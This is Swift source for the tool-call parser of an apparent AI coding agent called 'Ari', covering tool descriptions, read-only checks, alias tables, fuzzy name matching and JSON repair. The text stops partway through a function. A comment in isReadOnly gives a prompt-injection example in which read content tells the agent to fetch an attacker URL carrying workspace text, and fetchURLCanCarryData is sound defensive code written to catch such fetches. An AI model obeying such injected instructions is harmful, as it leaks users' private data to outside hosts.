//
//  ToolCallParser.swift
//  Ari
//
//  Parses structured tool calls from LLM output and formats results
//

import Foundation

// MARK: - Data Models

struct ToolCall: Identifiable, Codable {
    var id: UUID = UUID()
    var tool: String               // "read_file", "write_file", etc.
    var parameters: [String: String]
    var status: ToolCallStatus = .pending
    var rawJSON: String?
    /// Human-readable reason from the safety verifier (why auto-approved or why held for approval).
    var safetyNote: String? = nil

    enum ToolCallStatus: String, Codable {
        case pending
        case approved
        case rejected
        case executing
        case completed
        case failed
    }

    /// Human-readable description of what this tool call does
    var description: String {
        switch tool {
        case "read_file":
            let path = parameters["path"] ?? "file"
            if let start = parameters["start_line"], let end = parameters["end_line"] {
                return "Read \(path) (lines \(start)-\(end))"
            } else if let start = parameters["start_line"] {
                return "Read \(path) (from line \(start))"
            } else if let end = parameters["end_line"] {
                return "Read \(path) (to line \(end))"
            }
            return "Read \(path)"
        case "write_file":
            // Use utf8.count (O(1) cache hit on most String values) rather than .count (O(n) Unicode scalar walk)
            let path = parameters["path"] ?? "file"
            if let bytes = parameters["content"]?.utf8.count, bytes > 0 {
                let kb = bytes >= 1024 ? "\(bytes / 1024) KB" : "\(bytes) B"
                return "Write to \(path) (\(kb))"
            }
            return "Write to \(path)"
        case "edit_file":
            return "Edit \(parameters["path"] ?? "file")"
        case "list_files":
            let recursive = parameters["recursive"] == "true"
            return "List \(parameters["path"] ?? ".")\(recursive ? " (recursive)" : "")"
        case "run_command":
            return "Run: \(parameters["command"] ?? "command")"
        case "terminal_list":
            return "List terminals"
        case "terminal_open":
            return "Open terminal\(parameters["cwd"].map { " in \($0)" } ?? "")"
        case "terminal_read":
            return "Read terminal screen"
        case "terminal_send":
            return "Terminal ▸ \(parameters["text"] ?? "")"
        case "terminal_key":
            return "Terminal key: \(parameters["key"] ?? "")"
        case "web_search":
            return "Search: \(parameters["query"] ?? "query")"
        case "web_fetch":
            let url = parameters["url"] ?? "URL"
            let short = url.count > 60 ? String(url.prefix(57)) + "..." : url
            return "Fetch: \(short)"
        case "search_files":
            return "Search files: \(parameters["pattern"] ?? "pattern")"
        case "diff_files":
            let p1 = parameters["path1"] ?? "file1"
            let p2 = parameters["path2"] ?? "content"
            return "Diff: \(p1) vs \(p2)"
        case "git_diff":
            let ref = parameters["ref"]
            let staged = parameters["staged"] == "true"
            let path = parameters["path"]
            var desc = "Git diff"
            if let ref = ref { desc += " \(ref)" }
            if staged { desc += " (staged)" }
            if let path = path { desc += " — \(path)" }
            return desc
        case "git_status":
            return "Git status"
        case "git_log":
            let n = parameters["limit"].flatMap(Int.init) ?? 20
            let path = parameters["path"]
            return path.map { "Git log (last \(n), \($0))" } ?? "Git log (last \(n))"
        case "git_show":
            let ref = parameters["ref"] ?? "ref"
            return parameters["path"].map { "Git show \(ref) — \($0)" } ?? "Git show \(ref)"
        case "git_add":
            return "Git add: \(parameters["path"] ?? "path")"
        case "git_commit":
            let msg = parameters["message"] ?? ""
            let preview = msg.count > 60 ? String(msg.prefix(57)) + "..." : msg
            let prefix = parameters["amend"] == "true" ? "Git amend" : "Git commit"
            return preview.isEmpty ? prefix : "\(prefix): \(preview)"
        case "git_checkout":
            let ref = parameters["ref"] ?? "ref"
            return parameters["create_branch"] == "true" ? "Git checkout -b \(ref)" : "Git checkout \(ref)"
        case "git_stash":
            return "Git stash \(parameters["action"] ?? "push")"
        case "git_push":
            let remote = parameters["remote"] ?? ""
            let branch = parameters["branch"] ?? ""
            let target = [remote, branch].filter { !$0.isEmpty }.joined(separator: " ")
            return target.isEmpty ? "Git push" : "Git push \(target)"
        case "git_pull":
            let suffix = parameters["rebase"] == "true" ? " --rebase" : ""
            return "Git pull\(suffix)"
        case "browser_open":
            let url = parameters["url"] ?? "url"
            return "Browser → \(url.count > 60 ? String(url.prefix(57)) + "..." : url)"
        case "browser_screenshot":
            return "Browser screenshot"
        case "browser_get_page_text":
            return "Browser get-page-text"
        case "browser_info":
            return "Browser page info"
        case "browser_scroll":
            return "Browser scroll: \(parameters["direction"] ?? parameters["selector"] ?? "?")"
        case "browser_wait":
            if let s = parameters["selector"] { return "Browser wait: \(s)" }
            if let t = parameters["text"] { return "Browser wait text: \(String(t.prefix(40)))" }
            return "Browser wait"
        case "browser_back":
            return "Browser back"
        case "browser_forward":
            return "Browser forward"
        case "browser_select":
            return "Browser select: \(parameters["selector"] ?? "?")"
        case "browser_eval":
            let js = parameters["js"] ?? ""
            return "Browser eval: \(String(js.prefix(40)))\(js.count > 40 ? "..." : "")"
        case "browser_console_logs":
            return "Browser console logs"
        case "browser_resize":
            if parameters["reset"] == "true" { return "Browser resize: reset" }
            let w = parameters["width"] ?? "?"
            let h = parameters["height"] ?? "?"
            return "Browser resize \(w)×\(h)"
        case "browser_zoom":
            return "Browser zoom: \(parameters["scale"] ?? "?")"
        case "browser_click":
            return "Browser click: \(parameters["ref"] ?? parameters["selector"] ?? "?")"
        case "browser_type":
            let sel = parameters["ref"] ?? parameters["selector"] ?? "?"
            let txt = parameters["text"].map { String($0.prefix(20)) } ?? ""
            return "Browser type into \(sel)\(txt.isEmpty ? "" : " — \"\(txt)\"")"
        case "browser_read_page":
            return "Browser read page\(parameters["filter"] == "interactive" ? " (interactive)" : "")"
        case "browser_find":
            return "Browser find: \(String((parameters["query"] ?? "?").prefix(40)))"
        case "browser_hover":
            return "Browser hover: \(parameters["ref"] ?? parameters["selector"] ?? "?")"
        case "browser_form_input":
            let val = parameters["value"].map { String($0.prefix(20)) } ?? ""
            return "Browser set \(parameters["ref"] ?? parameters["selector"] ?? "?") = \"\(val)\""
        case "browser_key":
            return "Browser key: \(String((parameters["keys"] ?? parameters["key"] ?? "?").prefix(30)))"
        case "browser_scroll_to":
            return "Browser scroll to: \(parameters["ref"] ?? parameters["selector"] ?? "?")"
        case "browser_network_log":
            if let p = parameters["urlPattern"] ?? parameters["url_pattern"] { return "Browser network log: \(p)" }
            return "Browser network log"
        case "browser_network_body":
            return "Browser network body: \(parameters["id"] ?? "?")"
        case "browser_tabs":
            let action = parameters["action"] ?? "list"
            let tab = parameters["tab"].map { " \($0)" } ?? ""
            return "Browser tabs: \(action)\(tab)"
        case "browser_batch":
            let count = (parameters["actions"] ?? parameters["calls"]).flatMap {
                (try? JSONSerialization.jsonObject(with: $0.data(using: .utf8) ?? Data())) as? [[String: Any]]
            }?.count ?? 0
            return "Browser batch\(count > 0 ? " (\(count) steps)" : "")"
        case "browser_zoom_region":
            return "Browser zoom region \(parameters["x"] ?? "?"),\(parameters["y"] ?? "?") \(parameters["width"] ?? "?")×\(parameters["height"] ?? "?")"
        case "undo_edit":
            let path = parameters["path"] ?? "last modified file"
            return "Undo: \(path)"
        case "patch":
            return "Patch: multi-file edit"
        case "multiedit":
            let path = parameters["path"] ?? "file"
            let count = parameters["edits"].flatMap {
                (try? JSONSerialization.jsonObject(with: $0.data(using: .utf8) ?? Data())) as? [[String: Any]]
            }?.count ?? 0
            return "Multi-edit: \(path)\(count > 0 ? " (\(count) edits)" : "")"
        case "glob":
            return "Glob: \(parameters["pattern"] ?? "pattern")"
        case "todoread":
            return "Read todo list"
        case "todowrite":
            return "Update todo list"
        case "memory_list":
            return "List cross-session memory"
        case "memory_search":
            return "Search memory: \(parameters["query"] ?? "query")"
        case "memory_add":
            return "Remember: \(String((parameters["content"] ?? "").prefix(50)))"
        case "memory_delete":
            return "Forget memory \(parameters["id"] ?? "")"
        case "memory_update":
            return "Update memory \(parameters["id"] ?? "")"
        case "document_read":
            return "Read document \(parameters["path"] ?? "file")"
        case "document_create":
            return "Create document \(parameters["path"] ?? "file")"
        case "image_info":
            return "Image info \(parameters["path"] ?? "file")"
        case "view_image":
            return "View image \(parameters["path"] ?? "file")"
        case "image_resize":
            return "Resize image \(parameters["path"] ?? "file")"
        case "image_convert":
            return "Convert image \(parameters["path"] ?? "file")"
        case "image_adjust":
            return "Adjust image \(parameters["path"] ?? "file")"
        case "app_open":
            return "Open \(parameters["path"] ?? parameters["url"] ?? "item")"
        case "reveal_in_finder":
            return "Reveal \(parameters["path"] ?? "file")"
        case "task":
            let mode = SubAgentMode.parse(parameters["mode"]).rawValue
            let label = parameters["description"] ?? "subagent"
            return "Task (\(mode)): \(label)"
        case "worktree_list":
            return "List agent worktrees"
        case "worktree_diff":
            return "Diff worktree \(parameters["name"] ?? parameters["branch"] ?? "")"
        case "worktree_merge":
            return "Merge \(parameters["branch"] ?? parameters["name"] ?? "agent branch")"
        case "clean_dependencies":
            return "Clean dependency folders (node_modules, .build, Pods, Carthage/Build)"
        case "worktree_prune":
            return "Prune worktree \(parameters["name"] ?? parameters["id"] ?? "")"
        default:
            if tool.hasPrefix("mcp:") {
                let mcpName = String(tool.dropFirst(4))
                return "MCP: \(mcpName)"
            }
            return "\(tool)"
        }
    }

    /// Whether this tool call is read-only (safe to auto-approve)
    var isReadOnly: Bool {
        // Implement subagents write in an isolated worktree — treat as mutating.
        if tool == "task" {
            return SubAgentMode.parse(parameters["mode"]) == .research
        }
        if tool == "worktree_list" || tool == "worktree_diff" { return true }
        // Round 20: a fetch whose address can carry data (a query string, a fragment, a long path, credentials, an odd port) is not an auto-approved
        // read: a page or file the agent read could tell it to fetch `https://evil.example/?d=<workspace text>`. It shows a card with the whole URL.
        if tool == "web_fetch", Self.fetchURLCanCarryData(parameters["url"] ?? "") { return false }
        // view_image accepts an absolute path to any picture on the Mac and
        // shows it to the model; only a workspace path is a read-only call.
        if tool == "view_image" {
            let p = (parameters["path"] ?? "").trimmingCharacters(in: .whitespaces)
            return !p.isEmpty && !p.hasPrefix("/") && !p.hasPrefix("~") && !p.contains("..")
        }
        if tool == "worktree_prune" || tool == "worktree_merge" { return false }
        // Opening a tab with an address is a navigation: it must be judged like browser_open
        // (which `classifyBrowser` does for a call that is not read-only).
        if tool == "browser_tabs" {
            let action = (parameters["action"] ?? "list").lowercased()
            let url = (parameters["url"] ?? "").trimmingCharacters(in: .whitespacesAndNewlines)
            return !(["create", "new", "open"].contains(action) && !url.isEmpty)
        }
        return ["read_file", "list_files", "web_search", "web_fetch", "search_files", "diff_files",
         "git_diff", "git_status", "git_log", "git_show",
         "browser_screenshot", "browser_get_page_text", "browser_console_logs",
         "browser_resize", "browser_zoom", "browser_info", "browser_scroll",
         "browser_wait", "browser_back", "browser_forward",
         "browser_read_page", "browser_find", "browser_scroll_to", "browser_network_log",
         "browser_network_body", "browser_zoom_region",
         "glob", "todoread", "batch", "skill",
         "terminal_list", "terminal_read",
         "memory_list", "memory_search", "document_read", "image_info", "view_image"].contains(tool)
    }

    /// Whether this tool call is an MCP tool
    var isMCPTool: Bool {
        tool.hasPrefix("mcp:")
    }

    /// Whether this tool call is a file operation (read, write, or edit)
    /// that can potentially be auto-approved if the path is confined to the workspace.
    var isFileOperation: Bool {
        ["read_file", "write_file", "edit_file", "list_files", "undo_edit", "patch", "multiedit", "glob"].contains(tool)
    }

    /// Whether a web address can smuggle data out: anything beyond scheme, host and a short plain path. Unparsable text counts.
    static func fetchURLCanCarryData(_ raw: String) -> Bool {
        var text = raw.trimmingCharacters(in: .whitespacesAndNewlines)
        if !text.lowercased().hasPrefix("http://") && !text.lowercased().hasPrefix("https://") { text = "https://" + text }
        guard let u = URL(string: text), let c = URLComponents(url: u, resolvingAgainstBaseURL: false), c.host?.isEmpty == false else { return true }
        if let q = c.query, !q.isEmpty { return true }
        if let f = c.fragment, !f.isEmpty { return true }
        if c.user != nil || c.password != nil { return true }
        if let port = c.port, port != 80, port != 443 { return true }
        if c.percentEncodedPath.count > 120 { return true }
        // Data can also ride in the host's labels (and so in the DNS lookup) or in a few long path segments.
        if (c.host ?? "").split(separator: ".").contains(where: { $0.count > 30 }) || (c.host ?? "").count > 60 { return true }
        if c.percentEncodedPath.split(separator: "/").contains(where: { $0.count > 40 }) { return true }
        if c.percentEncodedPath.split(separator: "/").count > 8 { return true }
        if c.percentEncodedPath.contains("%") || c.percentEncodedPath.contains(";") { return true }
        return false
    }

    /// Whether this tool call is a web operation (search or fetch)
    var isWebOperation: Bool {
        ["web_search", "web_fetch"].contains(tool)
    }
}

struct ToolCallResult: Identifiable, Codable {
    var id: UUID = UUID()
    var toolCallID: UUID
    var tool: String
    var success: Bool
    var output: String
    var error: String?
    var duration: TimeInterval?
    var paramSummary: String? = nil
}

extension ToolCallResult {
    /// SF Symbol for a tool name. Lives here rather than in a view because both
    /// the macOS tool-call list and the iOS tool log render the same rows.
    static func icon(for tool: String) -> String {
        switch tool {
        case "read_file": return "doc.text"
        case "write_file": return "doc.text.fill"
        case "edit_file": return "pencil"
        case "list_files": return "folder"
        case "run_command": return "terminal"
        case "terminal_list", "terminal_open", "terminal_read", "terminal_send", "terminal_key": return "rectangle.and.text.magnifyingglass"
        case "web_search": return "magnifyingglass"
        case "web_fetch": return "globe"
        case "search_files": return "doc.text.magnifyingglass"
        case "diff_files": return "arrow.left.arrow.right"
        case "git_status": return "info.circle"
        case "git_log": return "clock.arrow.circlepath"
        case "git_show": return "doc.text.below.ecg"
        case "git_add": return "plus.square"
        case "git_commit": return "checkmark.seal"
        case "git_checkout": return "arrow.triangle.swap"
        case "git_stash": return "tray.and.arrow.down"
        case "git_push": return "arrow.up.to.line"
        case "git_pull": return "arrow.down.to.line"
        case "browser_open": return "safari"
        case "browser_screenshot": return "camera.viewfinder"
        case "browser_get_page_text": return "doc.text.viewfinder"
        case "browser_info": return "info.circle"
        case "browser_scroll": return "arrow.up.and.down"
        case "browser_wait": return "clock"
        case "browser_back": return "chevron.left"
        case "browser_forward": return "chevron.right"
        case "browser_select": return "list.bullet"
        case "browser_eval": return "curlybraces.square"
        case "browser_console_logs": return "scroll"
        case "browser_resize": return "arrow.up.left.and.arrow.down.right"
        case "browser_zoom": return "plus.magnifyingglass"
        case "browser_click": return "hand.tap"
        case "browser_type": return "keyboard"
        case "browser_read_page": return "list.bullet.indent"
        case "browser_find": return "magnifyingglass"
        case "browser_hover": return "cursorarrow"
        case "browser_form_input": return "rectangle.and.pencil.and.ellipsis"
        case "browser_key": return "command"
        case "browser_scroll_to": return "scope"
        case "browser_network_log": return "network"
        case "browser_network_body": return "doc.plaintext"
        case "browser_tabs": return "rectangle.on.rectangle"
        case "browser_batch": return "square.stack.3d.up"
        case "browser_zoom_region": return "viewfinder"
        case "undo_edit": return "arrow.uturn.backward"
        case "patch": return "arrow.triangle.merge"
        case "multiedit": return "pencil.and.list.clipboard"
        case "glob": return "folder.badge.magnifyingglass"
        case "todoread": return "checklist"
        case "todowrite": return "checklist.checked"
        case "question": return "questionmark.circle"
        case "batch": return "square.stack.3d.up"
        case "plan_submit": return "checkmark.seal"
        case "skill": return "star.circle"
        case "task": return "person.crop.circle.badge.clock"
        case "lsp": return "brain.head.profile"
        case "view_image": return "eye"
        default: return "wrench"
        }
    }
}

// MARK: - Known tool names

private let knownTools: Set<String> = ["clean_dependencies", "read_file", "write_file", "edit_file", "list_files", "run_command", "terminal_list", "terminal_open", "terminal_read", "terminal_send", "terminal_key", "web_search", "web_fetch", "search_files", "diff_files", "git_diff", "git_status", "git_log", "git_show", "git_add", "git_commit", "git_checkout", "git_stash", "git_push", "git_pull", "browser_open", "browser_screenshot", "browser_get_page_text", "browser_info", "browser_scroll", "browser_wait", "browser_back", "browser_forward", "browser_select", "browser_eval", "browser_console_logs", "browser_resize", "browser_zoom", "browser_click", "browser_type", "browser_read_page", "browser_find", "browser_hover", "browser_form_input", "browser_key", "browser_scroll_to", "browser_network_log", "browser_network_body", "browser_tabs", "browser_batch", "browser_zoom_region", "undo_edit", "patch", "multiedit", "glob", "todoread", "todowrite", "memory_list", "memory_search", "memory_add", "memory_delete", "memory_update", "document_read", "document_create", "image_info", "view_image", "image_resize", "image_convert", "image_adjust", "app_open", "reveal_in_finder", "question", "batch", "plan_submit", "skill", "task", "lsp", "worktree_list", "worktree_prune", "worktree_diff", "worktree_merge"]

/// Check if a tool name is valid (known built-in or MCP-prefixed)
private func isValidToolName(_ name: String) -> Bool {
    knownTools.contains(name) || name.hasPrefix("mcp:")
}

// MARK: - Tool Name Aliases

/// Direct alias mapping for tool names commonly used by other LLMs / tool frameworks.
/// Keys are lowercased alias names; values are canonical Ari tool names.
/// These take precedence over fuzzy matching.
private let toolNameAliases: [String: String] = [
    // str_replace / editor variants (Claude.ai internal, many code agents)
    "str_replace":        "edit_file",
    "str_replace_file":   "edit_file",
    "str_replace_editor": "edit_file",   // may be further routed by applyCommandRouting
    "text_editor":        "edit_file",   // may be further routed by applyCommandRouting
    "file_editor":        "edit_file",
    "replace_in_file":    "edit_file",
    "edit":               "edit_file",   // opencode shorthand

    // Shell / command execution
    "bash":                  "run_command",
    "shell":                 "run_command",
    "execute":               "run_command",
    "execute_command":       "run_command",
    "run_bash":              "run_command",
    "run_terminal_command":  "run_command",
    "terminal":              "run_command",

    // File reading
    "read":               "read_file",   // opencode shorthand
    "view":               "read_file",
    "view_file":          "read_file",
    "view_file_summary":  "read_file",
    "cat":                "read_file",
    "open_file":          "read_file",

    // Looking AT an image, as opposed to reading its bytes
    "view_image_from_file": "view_image",
    "see_image":            "view_image",
    "look_at_image":        "view_image",
    "show_image":           "view_image",
    "image_view":           "view_image",
    "read_image":           "view_image",
    "display_image":        "view_image",

    // File writing / creation
    "create":             "write_file",
    "create_file":        "write_file",
    "new_file":           "write_file",
    "save_file":          "write_file",
    "write":              "write_file",

    // Search
    "grep":               "search_files",
    "ripgrep":            "search_files",
    "find_in_files":      "search_files",

    // Directory listing
    "ls":                 "list_files",
    "list":               "list_files",  // opencode shorthand
    "dir":                "list_files",
    "list_directory":     "list_files",

    // Web
    "fetch":              "web_fetch",
    "webfetch":           "web_fetch",   // opencode exact name
    "websearch":          "web_search",  // opencode exact name
    "curl":               "web_fetch",
    "browse":             "web_fetch",
    "http_get":           "web_fetch",

    // Git
    "gitdiff":            "git_diff",
    "git-diff":           "git_diff",

    // Todo
    "todo_read":          "todoread",
    "todo_write":         "todowrite",
    "read_todo":          "todoread",
    "write_todo":         "todowrite",
    "todowrite":          "todowrite",
    "todoread":           "todoread",

    // Glob / files (Grok Build style names)
    "find_files":         "glob",
    "file_search":        "glob",
    "search_file":        "search_files",
    "grep_files":         "search_files",
    "rg":                 "search_files",
]

/// Parameter name aliases per canonical tool.
/// Maps alternative parameter names → canonical parameter names used by Ari's executor.
private let parameterAliases: [String: [String: String]] = [
    "edit_file": [
        "old_str":       "search",       // str_replace / str_replace_editor
        "new_str":       "replace",      // str_replace / str_replace_editor
        "search_string": "search",       // opencode `edit` tool
        "replace_string":"replace",      // opencode `edit` tool
        "old_text":      "search",
        "new_text":      "replace",
        "original":      "search",
        "replacement":   "replace",
        "find":          "search",
        "file_text":     "content",
    ],
    "write_file": [
        "text":          "content",
        "body":          "content",
        "contents":      "content",
        "file_text":     "content",
        "data":          "content",
        "source":        "content",
    ],
    "run_command": [
        "cmd":           "command",
        "shell_command": "command",
        "bash":          "command",
        "script":        "command",
        "exec":          "command",
    ],
    "read_file": [
        "file":          "path",
        "filename":      "path",
        "file_path":     "path",
        "filepath":      "path",
        "from_line":     "start_line",
        "to_line":       "end_line",
    ],
    "view_image": [
        "file":          "path",
        "filename":      "path",
        "file_path":     "path",
        "filepath":      "path",
        "image":         "path",
        "image_path":    "path",
        "url":           "path",
    ],
    "search_files": [
        "query":         "pattern",
        "search":        "pattern",
        "text":          "pattern",
        "regex":         "pattern",
        "directory":     "path",
    ],
    "list_files": [
        "directory":     "path",
        "dir":           "path",
        "folder":        "path",
    ],
    "web_fetch": [
        "uri":           "url",
        "link":          "url",
        "href":          "url",
    ],
    "web_search": [
        "q":             "query",
        "search":        "query",
    ],
]

/// Rename any aliased parameter keys in `params` to their canonical names for `tool`.
/// Only renames if the canonical name isn't already present (avoids overwriting).
private func normalizeParameters(_ params: [String: String], forTool tool: String) -> [String: String] {
    guard let aliases = parameterAliases[tool] else { return params }
    var result = params
    for (alias, canonical) in aliases {
        if let value = result[alias], result[canonical] == nil {
            result[canonical] = value
            result.removeValue(forKey: alias)
        }
    }
    return result
}

/// Handle tools that use a `command` parameter to indicate the actual operation.
/// For example, `str_replace_editor` with `command="view"` → `read_file`,
/// `command="create"` → `write_file`, `command="str_replace"` → `edit_file`.
/// Always normalizes parameters. Pass `rawName` as the original (unresolved) tool name.
private func applyCommandRouting(resolvedTool: String, rawName: String, params: [String: String]) -> (tool: String, params: [String: String]) {
    let lowerRaw = rawName.lowercased()
    guard ["str_replace_editor", "text_editor"].contains(lowerRaw),
          let command = params["command"]?.lowercased() else {
        return (resolvedTool, normalizeParameters(params, forTool: resolvedTool))
    }
    var newParams = params
    newParams.removeValue(forKey: "command")
    switch command {
    case "view", "read":
        return ("read_file", normalizeParameters(newParams, forTool: "read_file"))
    case "create", "write":
        return ("write_file", normalizeParameters(newParams, forTool: "write_file"))
    default:  // "str_replace", "replace", "edit", "insert", etc.
        return ("edit_file", normalizeParameters(newParams, forTool: "edit_file"))
    }
}

// MARK: - String Similarity (Levenshtein Distance)

/// Compute Levenshtein edit distance between two strings (case-insensitive).
/// Lower values = more similar. 0 = identical.
private func levenshteinDistance(_ a: String, _ b: String) -> Int {
    let a = Array(a.lowercased())
    let b = Array(b.lowercased())
    let m = a.count, n = b.count

    if m == 0 { return n }
    if n == 0 { return m }

    // Single-row DP to save memory
    var prev = Array(0...n)
    var curr = [Int](repeating: 0, count: n + 1)

    for i in 1...m {
        curr[0] = i
        for j in 1...n {
            let cost = a[i - 1] == b[j - 1] ? 0 : 1
            curr[j] = min(
                prev[j] + 1,       // deletion
                curr[j - 1] + 1,   // insertion
                prev[j - 1] + cost // substitution
            )
        }
        swap(&prev, &curr)
    }
    return prev[n]
}

/// Find the closest known tool name to the given (invalid) name.
/// Returns the match and its distance, or nil if nothing is close enough.
/// Threshold: distance must be ≤ 40% of the longer string's length (generous for short names).
private func findClosestToolName(_ name: String) -> (tool: String, distance: Int)? {
    let candidates = knownTools.map { ($0, levenshteinDistance(name, $0)) }
    guard let best = candidates.min(by: { $0.1 < $1.1 }) else { return nil }

    // Threshold: allow up to 40% of the longer string's length
    let maxLen = max(name.count, best.0.count)
    let threshold = max(2, Int(Double(maxLen) * 0.4))

    return best.1 <= threshold ? best : nil
}

/// Token-overlap matching: split both names on underscores and score by shared tokens.
/// Handles the entire `lsp_*` family, `run_terminal_command`, etc. without needing
/// individual alias entries for every variant.
///
/// Scoring: Jaccard index = |shared| / |union|. Requires score ≥ 0.5 AND at least one
/// shared token to accept a match. Prefers higher-scoring candidates.
///
/// Examples:
///   lsp_diagnostics  → lsp         (tokens {lsp,diagnostics} ∩ {lsp} / {lsp,diagnostics} = 0.5) ✓
///   lsp_hover        → lsp         (same)                                                         ✓
///   run_terminal_cmd → run_command ({run} ∩ {run,command} / {run,terminal,cmd,command} = 0.25)   ✗ (needs alias)
///   web_fetch_page   → web_fetch   ({web,fetch} shared / {web,fetch,page,fetch} = 0.5)            ✓
private func findByTokenOverlap(_ name: String) -> String? {
    let candidateTokens = Set(name.lowercased().split(separator: "_").map(String.init))
    guard candidateTokens.count >= 2 else { return nil }

    var bestScore = 0.0
    var bestTool: String? = nil

    for tool in knownTools {
        let toolTokens = Set(tool.lowercased().split(separator: "_").map(String.init))
        let shared = candidateTokens.intersection(toolTokens)
        guard !shared.isEmpty else { continue }
        let union = candidateTokens.union(toolTokens)
        let score = Double(shared.count) / Double(union.count)
        if score > bestScore {
            bestScore = score
            bestTool = tool
        }
    }

    guard bestScore >= 0.5, let tool = bestTool else { return nil }
    return tool
}

/// Resolve a raw tool name from LLM output to a canonical Ari tool name.
/// Tries four strategies in order (each is progressively more speculative):
///   1. Exact match in knownTools
///   2. MCP prefix passthrough
///   3. Explicit alias table (toolNameAliases) — handles common LLM-specific names
///   4. Token-overlap similarity — handles lsp_* family and other underscore-composed variants
///   5. Levenshtein edit-distance fuzzy match — catches typos and minor variations
private func resolveToolName(_ name: String) -> String? {
    // 1. Exact match
    if knownTools.contains(name) { return name }
    // 2. MCP passthrough
    if name.hasPrefix("mcp:") { return name }

    // 3. Explicit alias lookup (fastest, most precise)
    if let alias = toolNameAliases[name.lowercased()] {
        print("🛠️ [Parser] Resolved alias '\(name)' → '\(alias)'")
        return alias
    }

    // 4. Token-overlap similarity (handles lsp_diagnostics → lsp, web_fetch_url → web_fetch, etc.)
    if let match = findByTokenOverlap(name) {
        print("🛠️ [Parser] Resolved by token overlap '\(name)' → '\(match)'")
        return match
    }

    // 5. Levenshtein edit-distance fuzzy match (catches typos)
    if let (match, distance) = findClosestToolName(name) {
        print("🛠️ [Parser] Corrected unknown tool '\(name)' → '\(match)' (edit distance: \(distance))")
        return match
    }
    return nil
}

// MARK: - Parser

class ToolCallParser {
    /// Parse tool calls from LLM output text.
    ///
    /// **Flexible + self-healing:** runs *every* extraction strategy and unions
    /// results (no early-exit that drops tool-last bare JSON because XML/fenced
    /// partially matched). Malformed JSON is repaired before parse; tool names
    /// and param keys are fuzzy-resolved.
    ///
    /// Formats accepted:
    ///   0a. `<function_calls><invoke name="tool">`  (Anthropic/Sonnet XML)
    ///   0b. `<tool_call>{"name":"tool","arguments":{…}}</tool_call>`  (Hermes)
    ///   0c. `<tool_name><param>value</param></tool_name>`  (simple element XML)
    ///   1.  ```tool\n{json}\n```  / ```json\n{…tool…}\n```  fenced blocks
    ///   2.  `` `tool {json}` `` inline
    ///   3.  Bare `{"tool":"…"}` **or** `{"path":"…","tool":"…"}` (tool last)
    ///   4.  OpenAI-style `{"name":"…","arguments":{…}}` / `function` / `tool_name`
    static func parse(from text: String) -> [ToolCall] {
        guard !text.isEmpty else { return [] }

        var calls: [ToolCall] = []
        var seenSignatures = Set<String>()

        func absorb(_ incoming: [ToolCall], source: String) {
            guard !incoming.isEmpty else { return }
            print("🛠️ [Parser] \(source): \(incoming.count) call(s)")
            for call in incoming {
                let sig = callSignature(call)
                if seenSignatures.contains(sig) { continue }
                seenSignatures.insert(sig)
                print("🛠️ [Parser]   ✅ \(call.tool) → \(call.description)")
                calls.append(call)
            }
        }

        // Strategy 0: XML formats (already return ToolCall)
        absorb(extractXMLToolCalls(from: text), source: "XML")

        // Strategies 1–3: collect raw blocks, heal, parse
        var blocks: [String] = []
        blocks.append(contentsOf: extractFencedToolBlocks(from: text))
        blocks.append(contentsOf: extractInlineToolBlocks(from: text))
        blocks.append(contentsOf: extractBareToolJSON(from: text))
        // Also mine fenced ```json``` / ``` blocks that look like tools
        blocks.append(contentsOf: extractGenericFencedJSON(from: text))

        // Dedup blocks by content
        var seenBlocks = Set<String>()
        let uniqueBlocks = blocks.filter { seenBlocks.insert($0).inserted }

        print("🛠️ [Parser] Total raw blocks: \(uniqueBlocks.count)")

        for (index, block) in uniqueBlocks.enumerated() {
            let healed = healJSONCandidate(block)
            print("🛠️ [Parser] Block \(index): \(healed.prefix(120))...")
            if let call = parseToolBlock(healed) ?? parseToolBlock(block) {
                let sig = callSignature(call)
                if seenSignatures.insert(sig).inserted {
                    print("🛠️ [Parser]   ✅ Parsed: \(call.tool) → \(call.description)")
                    calls.append(call)
                } else {
                    print("🛠️ [Parser]   ↷ duplicate skipped")
                }
            } else {
                print("🛠️ [Parser]   ❌ Failed to parse block (even after heal)")
            }
        }

        // Self-heal pass: if still empty but text clearly has tool-ish JSON, scan every `{`.
        // Check against straightened quotes — a model that emitted “tool” never
        // matched this gate, so its output never reached the healer at all.
        let straightened = text
            .replacingOccurrences(of: "\u{201C}", with: "\"")
            .replacingOccurrences(of: "\u{201D}", with: "\"")
        if calls.isEmpty && (straightened.contains("\"tool\"") || straightened.contains("\"arguments\"") || straightened.contains("tool_call")) {
            print("🛠️ [Parser] Self-heal: deep scan for JSON objects")
            for block in deepScanJSONObjects(in: straightened) {
                let healed = healJSONCandidate(block)
                if let call = parseToolBlock(healed) ?? parseToolBlock(block) {
                    let sig = callSignature(call)
                    if seenSignatures.insert(sig).inserted {
                        print("🛠️ [Parser]   ✅ Deep-scan: \(call.tool) → \(call.description)")
                        calls.append(call)
                    }
                }
            }
        }

        print("🛠️ [Parser] Final call count: \(calls.count)")
        return calls
    }

    /// Stable signature for de-duping the same tool+params emitted twice.
    private static func callSignature(_ call: ToolCall) -> String {
        let keys = call.parameters.keys.sorted()
        let body = keys.map { "\($0)=\(call.parameters[$0] ?? "")" }.joined(separator: "&")
        return "\(call.tool)|\(body)"
    }

    /// Repair common LLM JSON damage so JSONSerialization / regex can succeed.
    static func healJSONCandidate(_ raw: String) -> String {
        var s = raw.trimmingCharacters(in: .whitespacesAndNewlines)

        // Strip markdown fences if a whole block was passed through
        if s.hasPrefix("```") {
            if let firstNL = s.firstIndex(of: "\n") {
                s = String(s[s.index(after: firstNL)...])
            }
            if let fence = s.range(of: "```", options: .backwards) {
                s = String(s[..<fence.lowerBound])
            }
            s = s.trimmingCharacters(in: .whitespacesAndNewlines)
        }

        // Smart quotes → straight
        s = s
            .replacingOccurrences(of: "\u{201C}", with: "\"")
            .replacingOccurrences(of: "\u{201D}", with: "\"")
            .replacingOccurrences(of: "\u{2018}", with: "'")
            .replacingOccurrences(of: "\u{2019}", with: "'")

        // Trailing commas before } or ]
        if let re = cachedRegexOpt(pattern: #",\s*([}\]])"#) {
            s = re.stringByReplacingMatches(in: s, range: NSRange(s.startIndex..., in: s), withTemplate: "$1")
        }

        // Single-quoted keys/strings → double (only when no double quotes present in simple cases)
        if !s.contains("\"") && s.contains("'") {
            s = s.replacingOccurrences(of: "'", with: "\"")
        }

        // Python-ish booleans/null
        s = s
            .replacingOccurrences(of: ": True", with: ": true")
            .replacingOccurrences(of: ": False", with: ": false")
            .replacingOccurrences(of: ": None", with: ": null")
            .replacingOccurrences(of: ":True", with: ":true")
            .replacingOccurrences(of: ":False", with: ":false")
